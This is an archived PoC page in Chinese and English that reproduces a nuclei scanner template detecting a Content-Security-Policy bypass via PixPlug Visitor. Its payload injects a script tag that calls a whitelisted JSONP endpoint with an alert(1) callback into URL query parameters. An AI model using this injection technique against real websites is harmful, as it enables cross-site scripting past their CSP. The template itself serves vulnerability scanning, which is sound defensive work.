---
title: 'pixplug-visitor-csp-bypass: Content-Security-Policy Bypass - PixPlug Visitor'
cve: ''
severity: 中危
type: ''
vendor: ''
product: PixPlug Visitor
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/pixplug-visitor-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/0zBVA9CmPGm6wGS3pac5ofIi-d7yQnO1ZA41-pSKDBW5xYOUakoyz5TbDP2mpHtugLh9EfycTuCIZudOSmw5qKEJC7mwz0rHL3yhL7SzpU7-la8juQxsbC4Gr5Y
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-pixplug-visitor_26651
---

# pixplug-visitor-csp-bypass: Content-Security-Policy Bypass - PixPlug Visitor

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0zBVA9CmPGm6wGS3pac5ofIi-d7yQnO1ZA41-pSKDBW5xYOUakoyz5TbDP2mpHtugLh9EfycTuCIZudOSmw5qKEJC7mwz0rHL3yhL7SzpU7-la8juQxsbC4Gr5Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：PixPlug Visitor
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: pixplug-visitor-csp-bypass

info:
  name: Content-Security-Policy Bypass - PixPlug Visitor
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,pixplug-visitor,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "pixplug.in"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: pixplug_visitor_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://visitor.pixplug.in/jsonp/getdata.php?callback=alert(1)"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "pixplug_visitor_csp_xss == true"
# digest: 490a0046304402206e02ec77935b1e801efb854ec4ca2e225a6e07274a6b24aa3a0b507a35cab8f6022041b84e9dc2e13facb858d88204b87943f087556722f9a90ca2f362e930fe7329:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pixplug-visitor-csp-bypass-content-security-policy-bypass-pixplug-visitor.yaml`](../../pocs/2025/2025_pixplug-visitor-csp-bypass-content-security-policy-bypass-pixplug-visitor.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/pixplug-visitor-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-pixplug-visitor_26651
